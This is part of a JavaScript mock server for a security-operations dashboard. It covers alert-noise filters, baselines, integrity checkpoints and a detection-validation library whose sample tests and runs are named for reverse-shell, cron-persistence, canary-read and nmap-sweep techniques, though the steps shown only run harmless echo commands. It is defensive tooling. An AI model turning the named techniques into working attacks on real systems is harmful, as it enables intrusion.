    if (BLOCKED_RULE.test(rule)) return { rule_id: rule, eligible: false, source: 'blocked', reason: 'never baselined', opted_in: false };
    if (rule in B.overrides) return { rule_id: rule, eligible: B.overrides[rule], source: 'override', reason: B.overrides[rule] ? 'opted in by an admin' : 'opted out by an admin', opted_in: B.overrides[rule] };
    const on = B.defaults.some((d) => (d.endsWith('*') ? rule.startsWith(d.slice(0, -1)) : rule === d));
    return { rule_id: rule, eligible: on, source: 'default', reason: on ? 'behavioral or anomaly rule, low and medium alerts' : 'not on the eligible list', opted_in: false };
  };
  if (p === '/api/noise/baseline' && method === 'GET') {
    const rules = [...new Set([...B.defaults, ...Object.keys(B.overrides), ...B.groups.map((g) => g.scope.rule_id)])].sort()
      .map((r) => ({ ...eligibility(r), groups: B.groups.filter((g) => g.scope.rule_id === r).length }));
    const counts = {};
    for (const g of B.groups) counts[g.status] = (counts[g.status] || 0) + 1;
    const pick = (...s) => B.groups.filter((g) => s.includes(g.status));
    return send(200, {
      enabled: true, mode: 'auto', public_mode: 'propose',
      settings: { mode: 'auto', public_mode: 'propose', min_hours: 24, min_days: 2, lookback_days: 14, internal_expiry_days: 90, public_expiry_days: 30, max_per_rule: 50, max_per_entity: 20, eligible_rules: B.defaults, run_minutes: 60 },
      intel: { active: false, indicators: 0 }, geo: { active: true }, counts, last_run: B.lastRun, last_report: null, rules,
      candidates: [...pick('proposed', 'refused'), ...pick('learning')], active: pick('active'), revoked: pick('revoked'),
    });
  }
  if (p === '/api/noise/baseline/run' && method === 'POST') {
    if (admin()) return;
    B.lastRun = iso(Date.now());
    audit('noise.baseline.run', 'baseline', '0 made, 0 proposed, 0 refused, 0 revoked, 0 expired');
    return send(200, { activated: [], proposed: [], refused: [], expired: [], renewed: 0, revoked_ids: [] });
  }
  if ((m = /^\/api\/noise\/baseline\/rules\/(.+)$/.exec(p)) && method === 'PUT') {
    if (admin()) return;
    const rule = decodeURIComponent(m[1]);
    if (BLOCKED_RULE.test(rule)) return send(400, { error: `${rule} is never baselined` });
    if (body.eligible === null || body.eligible === undefined) delete B.overrides[rule];
    else B.overrides[rule] = !!body.eligible;
    audit('noise.baseline.rule', rule, body.eligible === null ? 'default' : body.eligible ? 'opted in' : 'opted out');
    return send(200, eligibility(rule));
  }
  if ((m = /^\/api\/noise\/baseline\/([^/]+)(?:\/(approve|revoke))?$/.exec(p))) {
    const g = B.groups.find((x) => x.id === m[1]);
    if (!g) return send(404, { error: 'No such baseline.' });
    const now = iso(Date.now());
    if (m[2] === 'approve' && method === 'POST') {
      if (admin()) return;
      if (g.status !== 'proposed') return send(400, { error: `baseline ${g.id} is ${g.status}; only a proposed one can be approved` });
      Object.assign(g, { status: 'active', activated: now, approved_by: me.username, last_clean: now, note: `approved by ${me.username}`, expires: iso(Date.now() + 30 * 864e5) });
      audit('noise.baseline.approve', g.id);
      return send(200, g);
    }
    if (m[2] === 'revoke' && method === 'POST') {
      if (analyst()) return;
      if (g.status !== 'active' && g.status !== 'proposed') return send(400, { error: `baseline ${g.id} is ${g.status}, not active or proposed` });
      const reason = body.reason ? `revoked by ${me.username}: ${body.reason}` : `revoked by ${me.username}`;
      Object.assign(g, { status: 'revoked', revoked: now, revoked_by: me.username, note: reason });
      audit('noise.baseline.revoke', g.id, reason);
      return send(200, { group: g, reason, suppressed: { count: g.suppressed_7d, first: null, last: null, samples: [] } });
    }
    if (!m[2] && method === 'DELETE') {
      if (admin()) return;
      if (g.status === 'active') return send(400, { error: 'revoke an active baseline before forgetting it' });
      B.groups = B.groups.filter((x) => x !== g);
      audit('noise.baseline.forget', g.id, g.status);
      return send(204);
    }
  }
  return send(404, { error: 'No such baseline route.' });
}

function noiseRoutes({ st, p, method, Q, body, send, admin, analyst, audit, me }) {
  const N = (st.noise ||= noiseState(st.now));
  let m;
  if (p.startsWith('/api/noise/baseline')) return baselineRoutes({ st, p, method, body, send, admin, analyst, audit, me });
  const toml = (f) => `[sensor.filter]\nskip_kinds = [${f.skip_kinds.map((x) => JSON.stringify(x)).join(', ')}]\nignore_hosts = [${f.ignore_hosts.map((x) => JSON.stringify(x)).join(', ')}]\nignore_nets = [${f.ignore_nets.map((x) => JSON.stringify(x)).join(', ')}]\nignore_ports = [${f.ignore_ports.join(', ')}]\ncapture_filter = ${JSON.stringify(f.capture_filter)}\n`;
  const refused = (b) => (b.match?.conditions || []).some((c) => c.op !== 'ne' && ((c.field === 'kind' && /^(alert|audit|edr\.|deception|canary)/.test(c.value || '')) || (c.field === 'source' && c.value === 'airgap-secops')));
  const zero = { matched: 0, dropped: 0, aggregated: 0 };
  if (p === '/api/noise/filters' && method === 'GET') return send(200, { enabled: true, held: N.held, overflow: 0, filters: N.filters.map((f) => ({ ...f, active: f.enabled })) });
  if (p === '/api/noise/filters/dry-run' && method === 'POST') {
    if (analyst()) return;
    if (refused(body)) return send(400, { error: 'refused: security-relevant events can never be dropped or changed by a filter' });
    const agg = body.action?.type === 'aggregate';
    return send(200, { from: iso(Date.now() - 864e5), to: iso(Date.now()), scanned: 48210, truncated: false, matched: 1260, protected: 0, dropped: agg ? 1180 : 1260, kept: agg ? 80 : 0, aggregated_into: agg ? 80 : 0, thinned: 0, bytes_matched: 504000, bytes_saved: agg ? 472000 : 504000,
      by_host: [{ value: 'sensor-1', count: 1260 }], by_kind: [{ value: 'ndr.arp', count: 1260 }], samples: [] });
  }
  if (p === '/api/noise/filters' && method === 'POST') {
    if (admin()) return;
    if (refused(body)) return send(400, { error: 'refused: security-relevant events can never be dropped or changed by a filter' });
    if (!body.name || !body.reason) return send(400, { error: 'A filter needs a name and a reason.' });
    const id = body.id || body.name.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');
    const f = { id, name: body.name, owner: 'admin', reason: body.reason, created: iso(Date.now()), expires: body.expires || null, enabled: true, position: 100, shipped: false, match: body.match, action: body.action, hits_24h: zero, hits_7d: zero };
    N.filters.push(f);
    audit('noise.filter.create', id);
    return send(201, f);
  }
  if ((m = /^\/api\/noise\/filters\/([^/]+)\/hits$/.exec(p))) return send(200, { id: m[1], hours: [{ hour: iso(Date.now() - 36e5), matched: 182, dropped: 0, aggregated: 182 }] });
  if ((m = /^\/api\/noise\/filters\/([^/]+)$/.exec(p))) {
    if (admin()) return;
    const i = N.filters.findIndex((f) => f.id === m[1]);
    if (i < 0) return send(404, { error: 'No such filter.' });
    if (method === 'DELETE') { N.filters.splice(i, 1); audit('noise.filter.delete', m[1]); return send(204); }
    if (method === 'PATCH') { N.filters[i].enabled = !!body.enabled; audit('noise.filter.toggle', m[1], body.enabled ? 'enabled' : 'disabled'); return send(200, N.filters[i]); }
    if (method === 'PUT') { if (refused(body)) return send(400, { error: 'refused' }); Object.assign(N.filters[i], { name: body.name, reason: body.reason, match: body.match, action: body.action, expires: body.expires || null }); audit('noise.filter.update', m[1]); return send(200, N.filters[i]); }
  }
  if (p === '/api/noise/flush' && method === 'POST') { if (admin()) return; const n = N.held; N.held = 0; audit('noise.filter.flush', 'aggregates', `${n} released`); return send(200, { released: n }); }
  if (p === '/api/noise/suppressions' && method === 'GET') return send(200, { enabled: true, suppressions: N.suppressions.map((s) => ({ ...s, active: s.enabled })) });
  if (p === '/api/noise/suppressions/dry-run' && method === 'POST') {
    if (analyst()) return;
    return send(200, { from: iso(Date.now() - 7 * 864e5), to: iso(Date.now()), scanned: st.alerts.length, in_scope: 3, matched: 2, incidents: 1, samples: st.alerts.slice(0, 2) });
  }
  if (p === '/api/noise/suppressions' && method === 'POST') {
    if (analyst()) return;
    if (!(body.conditions || []).length) return send(400, { error: 'a suppression needs at least one entity or field condition' });
    if (!body.rule && !body.tag) return send(400, { error: 'a suppression is scoped to a rule id or a tag' });
    const id = body.id || body.name.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');
    const s = { id, name: body.name, rule: body.rule || '', tag: body.tag || '', conditions: body.conditions, reason: body.reason || '', author: 'analyst', created: iso(Date.now()), expires: body.expires || null, enabled: true, suppressed_24h: 0, suppressed_7d: 0 };
    N.suppressions.push(s);
    audit('noise.suppression.create', id);
    return send(201, s);
  }
  if ((m = /^\/api\/noise\/suppressions\/([^/]+)$/.exec(p))) {
    if (analyst()) return;
    const i = N.suppressions.findIndex((s) => s.id === m[1]);
    if (i < 0) return send(404, { error: 'No such suppression.' });
    if (N.suppressions[i].origin === 'baseline') return send(409, { error: `${m[1]} is a learned baseline entry; revoke it on the Baseline view` });
    if (method === 'DELETE') { N.suppressions.splice(i, 1); audit('noise.suppression.delete', m[1]); return send(204); }
    if (method === 'PATCH') { N.suppressions[i].enabled = !!body.enabled; audit('noise.suppression.toggle', m[1]); return send(200, N.suppressions[i]); }
    if (method === 'PUT') { Object.assign(N.suppressions[i], { name: body.name, rule: body.rule || '', tag: body.tag || '', conditions: body.conditions, reason: body.reason }); audit('noise.suppression.update', m[1]); return send(200, N.suppressions[i]); }
  }
  if (p === '/api/noise/suppressed') return send(200, N.suppressed.filter((a) => (!Q.rule || a.rule_id === Q.rule) && (!Q.suppression || a.suppression_id === Q.suppression)).slice(0, Number(Q.limit) || 100));
  if (p === '/api/noise/throttles') return send(200, { default_seconds: 0, throttles: N.throttles, windows: N.windows });
  if ((m = /^\/api\/noise\/throttles\/([^/]+)$/.exec(p))) {
    if (admin()) return;
    const rule = decodeURIComponent(m[1]);
    if (method === 'DELETE') { N.throttles = N.throttles.filter((t) => t.rule_id !== rule); audit('noise.throttle.delete', rule); return send(204); }
    if (!(body.window_secs >= 60)) return send(400, { error: 'a throttle window is 1 minute to 7 days' });
    const t = { rule_id: rule, window_secs: body.window_secs, reason: body.reason || '', author: 'admin', created: iso(Date.now()) };
    N.throttles = [...N.throttles.filter((x) => x.rule_id !== rule), t];
    audit('noise.throttle.set', rule, `${t.window_secs} s`);
    return send(200, t);
  }
  if (p === '/api/noise/known-good' && method === 'GET') return send(200, { kinds: ['host', 'ip', 'domain', 'process', 'user', 'service'], entries: N.known.filter((e) => !Q.kind || e.kind === Q.kind), ndr_known_good: N.known.filter((e) => e.kind === 'ip').map((e) => e.value) });
  if (p === '/api/noise/known-good' && method === 'POST') {
    if (admin()) return;
    if (!body.value) return send(400, { error: 'a known-good value is 1 to 512 printable characters' });
    const e = { id: Math.max(0, ...N.known.map((x) => x.id)) + 1, kind: body.kind, value: body.value, note: body.note || '', author: 'admin', created: iso(Date.now()), expires: body.expires || null };
    N.known.push(e);
    audit('noise.known_good.add', `${e.kind}:${e.value}`, e.note);
    return send(201, e);
  }
  if ((m = /^\/api\/noise\/known-good\/(\d+)$/.exec(p)) && method === 'DELETE') {
    if (admin()) return;
    const e = N.known.find((x) => x.id === Number(m[1]));
    if (!e) return send(404, { error: 'No such entry.' });
    N.known = N.known.filter((x) => x !== e);
    audit('noise.known_good.delete', `${e.kind}:${e.value}`);
    return send(204);
  }
  if (p === '/api/noise/insight') {
    if (Q.window && !['24h', '7d'].includes(Q.window)) return send(400, { error: 'window is 24h or 7d' });
    const k = Q.window === '7d' ? 7 : 1;
    const row = (value, events, share, extra = {}) => ({ value, events: events * k, bytes: events * k * 420, share, bytes_share: share, protected: false, filter: { name: `Noise: ${value}`, reason: '', match: { conditions: [{ field: 'kind', op: 'eq', value }] }, action: { type: 'aggregate', by: ['host', 'message'], window_secs: 900 } }, ...extra });
    return send(200, {
      window: Q.window || '24h', from: iso(Date.now() - k * 864e5), to: iso(Date.now()),
      totals: { events: 412000 * k, bytes: 173e6 * k, alerts: 214 * k, suppressed: 11 * k, throttled: 9 * k, filtered_dropped: 0, filtered_aggregated: 4368 * k },
      rules: [
        { rule_id: 'new-listening-service', alerts: 182 * k, share: 0.85, suppressed: 0, throttled: 0, top_entity: 'host:web1', top_entity_alerts: 40 * k, suppression: { name: 'new-listening-service on host:web1', rule: 'new-listening-service', conditions: [{ field: 'host', op: 'eq', value: 'web1' }], reason: '' } },
        { rule_id: 'ndr-ssh-nonstandard-port', alerts: 11 * k, share: 0.05, suppressed: 11 * k, throttled: 0, top_entity: 'ip:10.0.20.10', top_entity_alerts: 11 * k, suppression: { name: 'ndr-ssh-nonstandard-port on ip:10.0.20.10', rule: 'ndr-ssh-nonstandard-port', conditions: [{ field: 'ip', op: 'eq', value: '10.0.20.10' }], reason: '' } },
      ],
      kinds: [row('ndr.arp', 210000, 0.51), row('syslog', 98000, 0.24), { ...row('alert', 214, 0.0005), protected: true, filter: null }],
      sources: [row('sensor', 230000, 0.56), row('graylog', 150000, 0.36)],
      hosts: [row('sensor-1', 210000, 0.51, { alerts: 3 * k, alert_share: 0.014 }), row('web1', 42000, 0.1, { alerts: 40 * k, alert_share: 0.19 })],
      suggestions: [{ rule_id: 'new-listening-service', entity: 'host:web1', false_positives: 12, incidents: 4, last: iso(Date.now() - 2 * 36e5), suppression: { name: 'new-listening-service on host:web1', rule: 'new-listening-service', conditions: [{ field: 'host', op: 'eq', value: 'web1' }], reason: 'Closed as false positive on 4 incidents' } }],
    });
  }
  if (p === '/api/noise/edge' && method === 'GET') {
    return send(200, {
      filter: N.edge, policy_version: N.version, updated: iso(st.now - 36e5), author: 'admin', capture_filter_mode: 'userspace', sensor_toml: toml(N.edge),
      agents: (st.agents || []).slice(0, 3).map((a, i) => ({ id: a.id, hostname: a.hostname, online: a.online !== false, policy_version: N.version, current: i !== 2, filtered: 1200 * (i + 1), counters: { 'ndr.arp': 1200 * (i + 1) }, error: null })),
      sensors: [{ host: 'sensor-1', time: iso(st.now - 3e5), packets: 88120, events: 412, kinds: { 'ndr.arp': 412 } }],
    });
  }
  if (p === '/api/noise/edge' && method === 'PUT') {
    if (admin()) return;
    if ((body.skip_kinds || []).some((k) => /^(alert|audit|edr|ndr\.sensor|deception|canary)/.test(k) || k === '*')) return send(400, { error: 'refused: security-relevant kinds cannot be skipped' });
    if (body.capture_filter && /^(port|host|net)$/.test(body.capture_filter.trim())) return send(400, { error: 'capture filter at 4: a port needs a number' });
    N.edge = { skip_kinds: [], ignore_hosts: [], ignore_nets: [], ignore_ports: [], capture_filter: '', ...body };
    N.version = Math.random().toString(16).slice(2, 18).padEnd(16, '0');
    audit('noise.edge.update', 'default', `version ${N.version}`);
    return send(200, { filter: N.edge, policy_version: N.version, sensor_toml: toml(N.edge) });
  }
  if (p === '/api/noise/edge/check' && method === 'POST') {
    const f = String(body.capture_filter || '').trim();
    return send(200, /(?:^|\s)(port|host|net|and|or|not)$/.test(f) ? { ok: false, error: 'the filter ends early', at: f.length } : { ok: true });
  }
  if (p === '/api/noise/changes') return send(200, st.audit.filter((a) => a.action.startsWith('noise.')).map((a, i) => ({ id: i + 1, ...a })).slice(0, Number(Q.limit) || 100));
  return send(404, { error: 'No such noise route.' });
}

// A finding is explained when its alert's incident is closed as benign or as a false positive.
const explained = (st, a) => ['closed_benign', 'closed_false_positive'].includes(st.incidents.find((i) => i.id === a.incident_id)?.status);

function riskList(st) {
  const score = new Map();
  for (const a of st.alerts) for (const e of a.entities) {
    if (explained(st, a)) continue;
    const k = `${e.kind}:${e.value}`;
    const cur = score.get(k) || { entity: k, score: 0, findings: 0 };
    cur.score += a.risk; cur.findings += 1; score.set(k, cur);
  }
  return [...score.values()].sort((a, b) => b.score - a.score);
}

// Detection validation (docs/API.md "Validation"): a small test library, two
// runs (one emulation, one red-team import), coverage drawn from the mock's
// ATT&CK table, and one schedule that is off.
function validationSample(st) {
  const now = Date.now();
  const ag = st.agents[0];
  const t = (id, name, tech, tactic, rules, extra = {}) => ({
    id, name, description: `${name} on the test host.`, platform: 'linux', techniques: [{ id: tech, tactic, name }],
    requires: { programs: ['sh'], paths: [], canary: false, network: false }, expected_rules: rules, optional_rules: [], known_extras: [],
    steps: [{ line: `sh -c 'echo ${id}'` }], cleanup: [], expected_events: [{ kind: 'edr.process', action: 'process_start' }], notes: '', ...extra,
  });
  const tests = [
    t('discovery-system', 'System discovery', 'T1082', 'discovery', []),
    t('cron-file', 'Cron file persistence', 'T1053.003', 'persistence', ['cron-or-timer-created'], { cleanup: [{ line: 'rm -f -- /etc/cron.d/airgap-validate-{run}' }] }),
    t('reverse-shell-loopback', 'Reverse shell shaped command to localhost', 'T1059.004', 'execution', ['edr-reverse-shell']),
    t('canary-read', 'Canary file read', 'T1083', 'discovery', ['edr-canary-touched'], { requires: { programs: ['head'], paths: [], canary: true, network: false } }),
  ];
  const sets = [
    { id: 'persistence', name: 'Persistence', tests: ['cron-file'] },
    { id: 'all', name: 'Every test that stays on the host', tests: tests.map((x) => x.id) },
  ];
  const at = (m) => iso(now - m * 60000);
  const check = (run, seq, test, state, extra = {}) => ({
    id: `vc-${run}-${seq}`, run_id: run, seq, kind: 'emulation', test_id: test.id, label: test.name, techniques: test.techniques.map((x) => x.id),
    expected_rules: test.expected_rules, optional_rules: [], hosts: [ag.hostname], ips: [ag.address], marker: 'a1b2c3d4e5f6', command_id: null,
    started: at(90 - seq), finished: at(90 - seq), state, seen: [], missing: [], extras: [], events: [], detail: '', evaluated: at(80), source: null, ...extra,
  });
  const checks = [
    check('vr1', 0, tests[1], 'detected', { seen: [{ alert_id: uuid(1), rule_id: 'cron-or-timer-created', title: 'Cron job or timer created', time: at(89) }], events: [{ event: { kind: 'file', action: 'created' }, seen: 1 }] }),
    check('vr1', 1, tests[2], 'missed', { missing: ['edr-reverse-shell'], detail: 'No expected alert within the window.' }),
    check('vr1', 2, tests[3], 'skipped', { detail: 'no canary path in the policy' }),
    { id: 'vc-vr2-0', run_id: 'vr2', seq: 0, kind: 'redteam', test_id: null, label: 'nmap run against 10.0.10.20', techniques: ['T1046', 'T1595.001'], expected_rules: [], optional_rules: [],
      hosts: [], ips: ['10.0.10.20', '10.0.10.90'], marker: null, command_id: null, started: at(300), finished: at(295), state: 'missed', seen: [], missing: [], extras: [], events: [],
      detail: 'No alert naming T1046 or T1595.001 on the target within the window.', evaluated: at(280), source: { engagement: 'Lab sweep', tool: 'nmap', run_id: 'aaaa', technique_source: 'tool' } },
  ];
  const counts = (run) => checks.filter((c) => c.run_id === run).reduce((o, c) => ({ ...o, [c.state]: (o[c.state] || 0) + 1 }), {});
  const runs = [
    { id: 'vr1', kind: 'emulation', name: 'all', agent_id: ag.id, host: ag.hostname, author: 'alice', schedule_id: null, window_secs: 600, created: at(91), state: 'done' },
    { id: 'vr2', kind: 'redteam', name: 'Red team: Lab sweep', agent_id: null, host: null, author: 'alice', schedule_id: null, window_secs: 600, created: at(301), state: 'done' },
  ];
  for (const r of runs) r.counts = counts(r.id);
  const schedules = [{ id: 'vs1', name: 'Nightly persistence', agent_id: ag.id, tests: ['cron-file'], every_hours: 24, window_secs: 600, enabled: false, author: 'admin', created: at(2000), last_run: null, next_run: null }];
  return { tests, sets, checks, runs, schedules, seq: 2 };
}

function validationRoutes({ st, p, method, body, send, admin, analyst, audit }) {
  const V = (st.val ||= validationSample(st));
  let m;
  if (p === '/api/validation/tests' && method === 'GET') return send(200, { tests: V.tests, sets: V.sets, window_minutes: 10, redteam_dir: false });
  if (p === '/api/validation/runs' && method === 'GET') return send(200, { runs: V.runs });
  if (p === '/api/validation/runs' && method === 'POST') {
    if (analyst()) return;
    const ag = st.agents.find((a) => a.id === body.agent_id);
    if (!ag) return send(404, { error: 'agent not found' });
    const ids = body.set ? (V.sets.find((s) => s.id === body.set) || {}).tests : body.tests;
    if (!ids || !ids.length) return send(400, { error: 'choose at least one test or a test set' });
    const id = `vr${++V.seq}`;
    const run = { id, kind: 'emulation', name: body.set || `${ids.length} test(s)`, agent_id: ag.id, host: ag.hostname, author: 'mock', schedule_id: null, window_secs: (body.window_minutes || 10) * 60, created: iso(Date.now()), state: 'running', counts: { queued: ids.length } };
    const checks = ids.map((tid, seq) => { const t = V.tests.find((x) => x.id === tid) || V.tests[0]; return { id: `vc-${id}-${seq}`, run_id: id, seq, kind: 'emulation', test_id: t.id, label: t.name, techniques: t.techniques.map((x) => x.id), expected_rules: t.expected_rules, optional_rules: [], hosts: [ag.hostname], ips: [ag.address], marker: 'f00dfeed1234', command_id: null, started: null, finished: null, state: 'queued', seen: [], missing: [], extras: [], events: [], detail: '', evaluated: null, source: null }; });
    V.runs.unshift(run); V.checks.push(...checks); audit('validation.run', ag.hostname, id);
    return send(201, { run, checks });
  }
  if ((m = /^\/api\/validation\/runs\/([^/]+)(\/evaluate)?$/.exec(p))) {
    const run = V.runs.find((r) => r.id === m[1]);
    if (!run) return send(404, { error: 'validation run not found' });
    if (m[2] && method === 'POST') { if (analyst()) return; }
    else if (method !== 'GET') return send(405, { error: 'method not allowed' });
    return send(200, { run, checks: V.checks.filter((c) => c.run_id === run.id) });
  }
  if (p === '/api/validation/redteam' && method === 'POST') {
    if (analyst()) return;
    if (!Array.isArray(body.files) || !body.files.length) return send(400, { error: 'upload 1 to 5000 files' });
    const id = `vr${++V.seq}`;
    const run = { id, kind: 'redteam', name: 'Red team: upload', agent_id: null, host: null, author: 'mock', schedule_id: null, window_secs: 600, created: iso(Date.now()), state: 'done', counts: { missed: 1 } };
    const checks = [{ ...V.checks.find((c) => c.kind === 'redteam'), id: `vc-${id}-0`, run_id: id }];
    V.runs.unshift(run); V.checks.push(...checks);
    return send(201, { run, checks, skipped: [] });
  }
  if (p === '/api/validation/redteam/scan' && method === 'POST') { if (analyst()) return; return send(200, { runs: [] }); }
  if (p === '/api/validation/coverage' && method === 'GET') {
    const proof = V.checks.find((c) => c.state === 'detected');
    const techniques = st.attack.tactics.flatMap((t) => t.techniques.map((x) => ({ id: x.id, name: x.name, tactic: t.id, rules: x.rules, state: x.rules ? 'covered' : 'not_covered', validated: null, last: null, failing: false, tests: V.tests.filter((v) => v.techniques.some((q) => q.id === x.id)).map((v) => v.id) })));
    const covered = techniques.filter((x) => x.rules);
    covered.slice(0, 2).forEach((x, i) => { x.state = 'validated'; x.validated = { at: proof.finished, run_id: proof.run_id, check_id: proof.id, kind: 'emulation', label: proof.label, rules: ['cron-or-timer-created'] }; x.failing = i === 1; x.last = { state: i === 1 ? 'missed' : 'detected', at: proof.finished, run_id: 'vr1' }; });
    const gaps = techniques.filter((x) => x.failing || x.state === 'covered').map((x) => ({ technique: x.id, name: x.name, tactic: x.tactic, reason: x.failing ? 'regressed' : 'not_validated', detail: x.failing ? 'Validated, but the latest check did not see it fire.' : `${x.rules} rule(s) name it, but no check has proved one fires.`, rules: x.rules, tests: x.tests }));
    const count = (s) => techniques.filter((x) => x.state === s).length;
    return send(200, { summary: { techniques: techniques.length, validated: count('validated'), covered: count('covered'), not_covered: count('not_covered'), failing: techniques.filter((x) => x.failing).length }, techniques, gaps });
  }
  if (p === '/api/validation/schedules' && method === 'GET') return send(200, { schedules: V.schedules });
  if (p === '/api/validation/schedules' && method === 'POST') {
    if (admin()) return;
    if (!body.name || !body.agent_id) return send(400, { error: 'a schedule needs a name and an agent' });
    const s = { id: `vs${V.schedules.length + 1}`, name: body.name, agent_id: body.agent_id, tests: body.tests || (V.sets.find((x) => x.id === body.set) || V.sets[0]).tests, every_hours: body.every_hours || 24, window_secs: 600, enabled: !!body.enabled, author: 'mock', created: iso(Date.now()), last_run: null, next_run: body.enabled ? iso(Date.now()) : null };
    V.schedules.push(s); audit('validation.schedule', s.name, 'created');
    return send(201, s);
  }
  if ((m = /^\/api\/validation\/schedules\/([^/]+)$/.exec(p))) {
    if (admin()) return;
    const i = V.schedules.findIndex((s) => s.id === m[1]);
    if (i < 0) return send(404, { error: 'schedule not found' });
    if (method === 'DELETE') { V.schedules.splice(i, 1); return send(204); }
    if (method === 'PATCH') {
      const s = V.schedules[i];
      for (const k of ['name', 'agent_id', 'tests', 'every_hours']) if (body[k] !== undefined) s[k] = body[k];
      if (body.enabled !== undefined) { s.enabled = !!body.enabled; s.next_run = s.enabled ? iso(Date.now()) : null; }
      return send(200, s);
    }
  }
  return send(404, { error: 'Not found' });
}

// The real server parses the rule; the mock only catches the obvious mistakes.
function checkYaml(y) {
  if (!/^id:\s*\S+/m.test(y || '')) return { error: 'The rule needs an id field.', line: 1 };
  const lines = String(y).split('\n');
  const i = lines.findIndex((l) => /^detection:/.test(l));
  if (i < 0) return { error: 'The rule needs a detection section.', line: lines.length };
  const bad = lines.findIndex((l) => /^\t/.test(l));
  if (bad >= 0) return { error: 'Tabs are not allowed in YAML; indent with spaces.', line: bad + 1 };
  return null;
}

function serveStatic(root, p, res) {
  const rel = p === '/' ? '/index.html' : p;
  const file = path.normalize(path.join(root, rel));
  if (!file.startsWith(root)) { res.writeHead(403); return res.end(); }
  fs.readFile(file, (err, buf) => {
    if (err) { res.writeHead(404, { 'Content-Type': 'text/plain' }); return res.end('Not found'); }
    res.writeHead(200, { 'Content-Type': MIME[path.extname(file)] || 'application/octet-stream', 'Cache-Control': 'no-store' });
    res.end(buf);
  });
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  const mock = createMock();
  const port = Number(process.argv[2] || 8099);
  mock.listen(port).then((u) => console.log(`airgap-secops UI mock at ${u}  (sign in as admin, analyst or viewer; password: mock)`));
}

// Tamper evidence (docs/API.md "Integrity"): five chains, checkpoints signed every
// 15 minutes, a Graylog and a file witness, and a verify that passes.
function integrityState(now) {
  const MIN = 60000;
  const hex = (n) => (n.toString(16).padStart(8, '0').repeat(8)).slice(0, 64);
  const streams = [['audit', 1843], ['alerts', 412], ['cases', 977], ['incidents', 236], ['partitions', 31]];
  const keyId = '4cca1bd21922eab6';
  const checkpoints = [];
  let id = 1;
  for (let k = 7; k >= 0; k--) {
    for (const [stream, n] of streams) checkpoints.unshift({ id: id++, stream, seq: n - k * 3, head: hex(n * 31 + k), time: iso(now - (k * 15 + 4) * MIN), key_id: keyId, signature: 'bW9jayBzaWduYXR1cmUgb25seQ==', witnesses: { graylog: true, file: true } });
  }
  checkpoints.sort((a, b) => b.id - a.id);
  const latest = (s) => checkpoints.find((c) => c.stream === s);
  return {
    checkpoints,
    keyId,
    chains: streams.map(([stream, records]) => ({ stream, records, head: hex(records * 31), last_record: iso(now - 3 * MIN), last_checkpoint: latest(stream) })),
    lastVerify: null,
    verify(deep) {
      const t = iso(Date.now());
      return {
        time: t, ok: true, key_id: keyId,
        streams: streams.map(([stream, records]) => ({ stream, records, head: hex(records * 31), checkpoints: checkpoints.filter((c) => c.stream === stream).length, last_checkpoint: { time: latest(stream).time, seq: latest(stream).seq }, first_break: null })),
        witnesses: [{ kind: 'graylog', target: 'https://10.0.10.62', reachable: true, error: null, checkpoints: 480, unreadable: 0 }, { kind: 'file', target: '/mnt/witness/airgap-secops.checkpoints', reachable: true, error: null, checkpoints: 2160, unreadable: 0 }],
        partitions_checked: deep ? ['2026-11-16', '2026-11-17'] : ['2026-12-01'],
        issues: [{ level: 'warning', kind: 'late_events', stream: 'partitions', seq: 31, ref: '2026-12-14', message: '2026-12-14 gained 12 event(s) after it was sealed; the server reseals it' }],
        issues_total: 1, first_break: null,
      };
    },
  };
}

function integrityRoutes({ st, p, method, Q, body, send, admin, audit }) {
  if (admin()) return;
  const I = (st.integrity ||= integrityState(st.now));
  if (!I.lastVerify) I.lastVerify = I.verify(false);
  if (p === '/api/integrity' && method === 'GET') {
    return send(200, {
      enabled: true,
      key: { present: true, key_id: I.keyId, public_key: `ed25519 bW9jay1wdWJsaWMta2V5LW5vdC1yZWFsLTMyYnl0ZXM= ${I.keyId}`, public_key_file: '/etc/airgap-secops/integrity.pub', error: null },
      checkpoint_minutes: 15, verify_minutes: 60,
      chains: I.chains,
      last_checkpoint: I.checkpoints[0],
      witnesses: [{ kind: 'graylog', target: '10.0.10.62:12201', last_sent: I.checkpoints[0].time, last_error: null, pending: 0 }, { kind: 'file', target: '/mnt/witness/airgap-secops.checkpoints', last_sent: I.checkpoints[0].time, last_error: null, pending: 0 }],
      sweep_error: null,
      last_verify: I.lastVerify,
    });
  }
  if (p === '/api/integrity/checkpoints' && method === 'GET') {
    const streams = ['audit', 'alerts', 'cases', 'incidents', 'partitions'];
    if (Q.stream && !streams.includes(Q.stream)) return send(400, { error: `no stream "${Q.stream}"` });
    return send(200, I.checkpoints.filter((c) => !Q.stream || c.stream === Q.stream).slice(0, Math.min(Number(Q.limit) || 100, 5000)));
  }
  if (p === '/api/integrity/verify' && method === 'POST') {
    I.lastVerify = I.verify(Boolean(body.deep));
    audit('integrity.verify', body.deep ? 'deep' : '', 'passed');
    return send(200, I.lastVerify);
  }
  return send(404, { error: `No route for ${method} ${p}.` });
}
